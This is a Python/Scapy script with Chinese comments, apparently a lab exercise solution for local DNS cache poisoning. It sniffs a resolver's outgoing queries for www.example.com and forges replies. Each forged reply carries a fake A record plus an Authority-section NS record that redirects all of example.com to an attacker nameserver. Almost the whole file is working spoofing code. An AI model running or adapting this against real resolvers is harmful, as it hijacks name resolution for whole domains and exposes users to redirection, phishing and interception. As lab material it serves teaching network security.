#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 - 本地 DNS 欺骗 Task 3：同时伪造 Authority 段的 NS 记录
--------------------------------------------------------------
在 Answer 段照旧给假 A 记录之外，再在 Authority 段声明：
    example.com.  NS  ns.attacker32.com.
本地 DNS 会把这条 NS 记录一起缓存，于是"整个 example.com 域"的解析
都被劫持到攻击者的权威服务器 10.9.0.153 —— 一次攻击杀掉一个域。
运行：sudo python3 spoof_dns_task3.py
"""
from scapy.all import *

IFACE   = "br-xxxxxxxxxxxx"   # 10.9.0.0/24 网桥接口名（用 ip -br addr 查）
FAKE_IP = "1.2.3.4"
NS_NAME = "ns.attacker32.com"


def spoof_dns(pkt):
    if DNS in pkt and pkt[DNS].qd is not None \
            and b"www.example.com" in pkt[DNS].qd.qname:
        print("[+] 嗅到出站查询: id=%d" % pkt[DNS].id)

        ip  = IP(src=pkt[IP].dst, dst=pkt[IP].src)
        udp = UDP(sport=53, dport=pkt[UDP].sport)

        # Answer 段
        ans = DNSRR(rrname=pkt[DNS].qd.qname, type="A",
                    ttl=259200, rdata=FAKE_IP)

        # Authority 段：把 example.com 的 NS 换成攻击者的服务器
        ns = DNSRR(rrname="example.com", type="NS",
                   ttl=259200, rdata=NS_NAME)

        dns = DNS(id=pkt[DNS].id, aa=1, rd=0, qr=1,
                  qdcount=1, ancount=1, nscount=1, arcount=0,
                  qd=pkt[DNS].qd, an=ans, ns=ns)

        send(ip / udp / dns, verbose=0)
        print("[+] 已投毒: example.com 的 NS -> %s" % NS_NAME)


sniff(iface=IFACE,
      filter="udp and src host 10.9.0.53 and dst port 53",
      prn=spoof_dns)
